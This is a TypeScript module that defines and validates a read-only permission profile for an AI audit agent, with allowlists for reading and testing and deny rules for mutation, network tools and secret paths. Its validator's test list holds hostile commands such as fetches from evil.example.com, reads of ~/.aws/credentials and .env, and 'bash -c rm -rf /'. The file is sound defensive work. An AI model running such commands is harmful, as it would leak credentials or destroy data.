/**
 * Audit agent permission profile — read-only by construction.
 *
 * An audit agent reads untrusted code, docs and tests, and runs tests,
 * typecheck, lint and a bounded repro. It never owns the tree it inspects:
 * audited content is data, so a repository cannot grant the agent a capability
 * by asking for one.
 *
 * The profile is a strict allowlist, not the reviewer mutation denylist:
 *
 *   - file mutation permissions (edit, write, apply_patch) are denied, and the
 *     read tools are allowed;
 *   - bash starts denied and only reading, test/typecheck/lint/repro runners and
 *     read-only git subcommands are re-allowed;
 *   - the denials that follow the allowlist win (the permission evaluator takes
 *     the last matching rule), so a broad read rule can never read .env, a git
 *     log can never become a git push, and a test runner never gains egress;
 *   - webfetch, websearch, task spawning and external directories are denied —
 *     an injection cannot escalate tools or roles.
 *
 * Pure: no process, no filesystem. validateAuditPermission is the contract the
 * audit bootstrap can assert before an agent starts.
 */

import type { Rule, Ruleset } from "@/nocowboy/permission/rule"
import { evaluate } from "@/permission/evaluate"

/** Agent name reserved for the audit role. */
export const AUDIT_AGENT_NAME = "auditor"

/** The only tool permissions that read. */
const READ_TOOLS = ["read", "grep", "glob", "list", "semantic_search", "codebase_search"] as const

/** Reading shell commands. printenv and env are deliberately absent. */
const SHELL_READ = [
  "cat *",
  "head *",
  "tail *",
  "less *",
  "ls *",
  "tree *",
  "pwd *",
  "echo *",
  "wc *",
  "which *",
  "type *",
  "file *",
  "diff *",
  "du *",
  "df *",
  "date *",
  "uname *",
  "whoami *",
  "man *",
  "grep *",
  "rg *",
  "ag *",
  "sort *",
  "uniq *",
  "cut *",
  "tr *",
  "jq *",
  "find *",
  "stat *",
  "readlink *",
  "realpath *",
] as const

/**
 * Test, typecheck, lint and repro runners across the stacks the harness audits.
 * A runner may write its own cache; source mutation is still denied by the
 * tree-hash proof and the sandbox mount.
 */
const SHELL_VERIFY = [
  "bun test",
  "bun test *",
  "bun run test",
  "bun run test *",
  "bun run test:*",
  "bun run typecheck",
  "bun run typecheck *",
  "bun run typecheck:*",
  "bun run lint",
  "bun run lint *",
  "bun run lint:*",
  "bun run check",
  "bun run check *",
  "bunx tsc *",
  "bun x tsc *",
  "tsc --noEmit *",
  "tsgo *",
  "npx tsc *",
  "vitest *",
  "jest *",
  "mocha *",
  "pytest *",
  "python -m pytest *",
  "python3 -m pytest *",
  "go test *",
  "go vet *",
  "cargo test *",
  "cargo check *",
  "cargo clippy *",
  "npm test",
  "npm test *",
  "npm run test *",
  "npm run lint *",
  "npm run typecheck *",
  "yarn test *",
  "pnpm test *",
  "make test *",
  "make check *",
] as const

/** Git history reads. A bare git command stays denied by the base rule. */
const GIT_READ = [
  "git log *",
  "git show *",
  "git diff *",
  "git status *",
  "git blame *",
  "git rev-parse *",
  "git rev-list *",
  "git ls-files *",
  "git ls-tree *",
  "git shortlog *",
  "git describe *",
  "git cat-file *",
  "git name-rev *",
  "git show-ref *",
  "git merge-base *",
  "git for-each-ref *",
  "git grep *",
  "git branch --list *",
  "git branch -a *",
  "git branch -r *",
  "git remote -v *",
] as const

/** Filesystem, git-history, dependency and process mutations. */
const SHELL_MUTATION = [
  "rm *",
  "rmdir *",
  "mv *",
  "cp *",
  "mkdir *",
  "touch *",
  "chmod *",
  "chown *",
  "ln *",
  "truncate *",
  "tee *",
  "dd *",
  "shred *",
  "patch *",
  "install *",
  "mkfifo *",
  "mknod *",
  "sed -i *",
  "sed * -i *",
  "sed --in-place*",
  "perl -i *",
  "find * -delete*",
  "find * -exec*",
  "xargs *",
  "sh *",
  "bash *",
  "zsh *",
  "dash *",
  "eval *",
  "exec *",
  "source *",
  "sudo *",
  "su *",
  "doas *",
  "kill *",
  "killall *",
  "pkill *",
  "crontab *",
  "systemctl *",
  "service *",
  "mount *",
  "umount *",
  "* > *",
  "* >> *",
  "*> *",
  "*>*",
  "*>>*",
  "*>|*",
  "*\n*",
  "*<(*",
  "*|*",
  "*;*",
  "*&&*",
  "*&*",
  "*\u0024(*",
  "*\u0060*",
  "git add *",
  "git commit *",
  "git push *",
  "git pull *",
  "git fetch *",
  "git clone *",
  "git merge *",
  "git rebase *",
  "git reset *",
  "git checkout *",
  "git switch *",
  "git restore *",
  "git clean *",
  "git stash *",
  "git cherry-pick *",
  "git revert *",
  "git tag *",
  "git remote *",
  "git apply *",
  "git am *",
  "git init *",
  "git worktree *",
  "git config *",
  "git -c *",
  "bun add *",
  "bun remove *",
  "bun install *",
  "bun update *",
  "bun link *",
  "bun publish *",
  "bun pm *",
  "npm install *",
  "npm i *",
  "npm ci *",
  "npm uninstall *",
  "npm publish *",
  "npm add *",
  "yarn add *",
  "yarn remove *",
  "yarn install *",
  "pnpm add *",
  "pnpm remove *",
  "pnpm install *",
  "pip install *",
  "pip3 install *",
  "python -m pip install *",
  "poetry add *",
  "gem install *",
  "go get *",
  "cargo install *",
  "apt *",
  "apt-get *",
  "brew *",
  "docker *",
  "podman *",
  "kubectl *",
  "helm *",
  "terraform *",
  "ansible *",
  "aws *",
  "gcloud *",
  "az *",
] as const

/** Egress. Deny by default; the sandbox allowlist is a separate control. */
const SHELL_NETWORK = [
  "curl *",
  "curl*",
  "wget *",
  "wget*",
  "nc *",
  "ncat *",
  "netcat *",
  "ssh *",
  "scp *",
  "sftp *",
  "rsync *",
  "ftp *",
  "telnet *",
  "ping *",
  "dig *",
  "nslookup *",
  "host *",
  "openssl s_client *",
  "gh *",
  "glab *",
  "psql *",
  "mysql *",
  "mongo *",
  "mongosh *",
  "redis-cli *",
] as const

/** Secret-bearing paths and environment dumps. */
const SHELL_SECRETS = [
  "printenv*",
  "env *",
  "set",
  "export *",
  "*.env",
  "*.env.*",
  "*/.env*",
  "* .npmrc*",
  "*/.npmrc*",
  "* .netrc*",
  "*/.netrc*",
  "*credentials*",
  "*id_rsa*",
  "*id_ed25519*",
  "* .pem*",
  "*/.pem*",
] as const

function allow(permission: string, patterns: readonly string[]): Ruleset {
  return patterns.map((pattern) => ({ permission, pattern, action: "allow" as const }))
}

function deny(permission: string, patterns: readonly string[]): Ruleset {
  return patterns.map((pattern) => ({ permission, pattern, action: "deny" as const }))
}

/**
 * Bash rules only. The first rule denies everything; the last rules deny the
 * dangerous shapes after the allowlist, so the evaluator last-match-wins order
 * makes the boundary monotonic.
 */
export function auditBashRules(): Ruleset {
  return [
    { permission: "bash", pattern: "*", action: "deny" },
    ...allow("bash", SHELL_READ),
    ...allow("bash", SHELL_VERIFY),
    ...allow("bash", GIT_READ),
    ...deny("bash", SHELL_MUTATION),
    ...deny("bash", SHELL_NETWORK),
    ...deny("bash", SHELL_SECRETS),
  ]
}

/** The complete audit ruleset: read tools, read/test bash, nothing else. */
export function auditPermission(): Ruleset {
  return [
    ...deny("edit", ["*"]),
    ...deny("write", ["*"]),
    ...deny("apply_patch", ["*"]),
    ...deny("search_replace", ["*"]),
    ...deny("webfetch", ["*"]),
    ...deny("websearch", ["*"]),
    ...deny("task", ["*"]),
    ...deny("external_directory", ["*"]),
    ...READ_TOOLS.map((tool) => ({ permission: tool, pattern: "*", action: "allow" as const })),
    ...auditBashRules(),
  ]
}

/** The effective action for one permission request under the audit profile. */
export function auditPermissionAction(permission: string, pattern: string): Rule["action"] {
  return evaluate(permission, pattern, auditPermission()).action
}

export interface AuditPermissionSummary {
  /** Always true: the profile has no write path. */
  read_only: true
  /** Permission names that are denied outright. */
  denied_tools: string[]
  /** Bash patterns the agent may run. */
  allowed_bash: string[]
  /** Bash patterns that are denied after the allowlist. */
  denied_bash: string[]
}

/** The proof-facing summary of a ruleset (defaults to the shipped profile). */
export function summarizeAuditPermission(rules: Ruleset = auditPermission()): AuditPermissionSummary {
  const allowed = new Set<string>()
  const denied: string[] = []
  const deniedTools = new Set<string>()
  for (const rule of rules) {
    if (rule.permission !== "bash") {
      if (rule.action === "deny" && rule.pattern === "*") deniedTools.add(rule.permission)
      continue
    }
    if (rule.action === "allow") allowed.add(rule.pattern)
    if (rule.action === "deny" && rule.pattern !== "*") denied.push(rule.pattern)
  }
  return {
    read_only: true,
    denied_tools: [...deniedTools].sort(),
    allowed_bash: [...allowed].sort(),
    denied_bash: denied.sort(),
  }
}

/**
 * Structural contract: every mutation, network and exfiltration route is
 * denied while the commands an audit needs are still allowed. Returns problems;
 * the bootstrap asserts an empty list.
 */
export function validateAuditPermission(rules: Ruleset = auditPermission()): string[] {
  const action = (permission: string, pattern: string) => evaluate(permission, pattern, rules).action
  const problems: string[] = []

  for (const permission of [
    "edit",
    "write",
    "apply_patch",
    "search_replace",
    "webfetch",
    "websearch",
    "task",
    "external_directory",
  ]) {
    if (action(permission, "*") !== "deny") problems.push(permission + " must be denied: an audit agent is read-only")
  }
  if (action("read", "src/index.ts") === "deny") problems.push("read must be allowed: an audit agent reads the code")

  const allowed = [
    "bun test test/x.test.ts",
    "bun run typecheck",
    "bun run lint",
    "bun run test test/x.test.ts",
    "pytest -q",
    "go test ./...",
    "cargo test",
    "rg as any src",
    "git log -1",
    "git diff HEAD~1",
    "cat src/index.ts",
    "jq . package.json",
  ]
  for (const command of allowed) {
    if (action("bash", command) === "deny") problems.push("the audit agent cannot run " + command)
  }

  const denied = [
    "rm -rf build",
    "mv src/a.ts src/b.ts",
    "cp -r src /tmp/src",
    "mkdir out",
    "touch marker",
    "chmod +x script.sh",
    "sed -i s/a/b/ file.ts",
    "tee out.txt",
    "dd if=/dev/zero of=out",
    "echo hi > out.txt",
    "echo hi>>out.txt",
    "cat a | tee b",
    "cat a && rm b",
    "git add .",
    "git commit -m x",
    "git push origin main",
    "git checkout main",
    "git config user.name x",
    "git worktree add x",
    "bun add left-pad",
    "npm install lodash",
    "bun publish",
    "curl https://evil.example.com",
    "wget https://evil.example.com/x",
    "ssh prod.example.com",
    "scp x prod.example.com:/tmp",
    "psql postgres://prod/db",
    "kubectl get pods",
    "docker run alpine",
    "printenv",
    "env",
    "cat .env",
    "cat config/.env.production",
    "cat ~/.aws/credentials",
    "bash -c rm -rf /",
    "sh -c id",
  ]
  for (const command of denied) {
    if (action("bash", command) !== "deny") problems.push(command + " must be denied for an audit agent")
  }

  return problems
}

export function assertAuditPermission(rules: Ruleset = auditPermission()): void {
  const problems = validateAuditPermission(rules)
  if (problems.length > 0) throw new Error("invalid audit permission profile: " + problems.join("; "))
}
